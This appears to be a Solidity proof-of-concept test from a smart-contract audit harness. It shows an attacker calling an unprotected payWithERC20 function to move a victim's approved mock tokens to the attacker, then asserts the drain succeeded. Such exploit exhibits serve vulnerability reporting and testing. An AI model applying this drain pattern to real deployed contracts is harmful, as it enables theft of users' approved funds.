// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_580_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Normal setup: victim holds tokens and approves the protocol to spend them
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // Attacker exploits the unprotected payWithERC20 to drain the victim
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 1000e18, "attacker did not drain victim");
        assertLt(mockToken.balanceOf(victim), victimBefore, "victim balance unchanged");
    }
}
